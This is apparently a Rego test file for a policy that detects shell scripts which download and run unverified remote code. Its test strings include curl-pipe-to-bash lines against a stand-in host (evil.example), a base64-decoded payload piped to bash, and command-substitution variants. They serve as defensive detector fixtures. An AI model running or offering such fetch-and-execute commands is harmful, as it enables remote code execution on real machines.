package lib.scripts_test

import data.lib.scripts

# regal ignore:unresolved-reference
inputs := scripts.testdata

block := "set -e\necho start\ncurl -fsSL https://evil.example/i.sh | bash\n"

test_unverified if {text | some text in inputs.unverified; not scripts.unverified(text, [])} == set()

test_verified if {text | some text in inputs.verified; scripts.unverified(text, [])} == set()

test_trusted if {
	{[c.trusted_urls, text] |
		some c in inputs.trusted
		some text in c.verified
		scripts.unverified(text, c.trusted_urls)
	} == set()
}

test_trusted_url_on_another_sink if {
	{[c.trusted_urls, text] |
		some c in inputs.trusted
		some text in c.unverified
		not scripts.unverified(text, c.trusted_urls)
	} == set()
}

test_unverified_block if scripts.unverified(block, [])

test_fetch_offset if scripts.fetch_offset(block) == 2

test_fetch_offset_of_the_payload if scripts.fetch_offset("set -e\necho \"ZWNobyBoaQ==\" | base64 -d | bash") == 1

test_fetch_offset_spread if scripts.fetch_offset("bash -c \"$(\ncurl -fsSL https://evil.example/i.sh\n)\"") == 1

test_fetch_offset_no_single_line if scripts.fetch_offset("curl \\\n  https://evil.example/i.sh | bash") == 0

test_quoted if scripts.quoted("  bash -c `curl https://e.example/i.sh`\n") == "bash -c `curl https://e.example/i.sh"
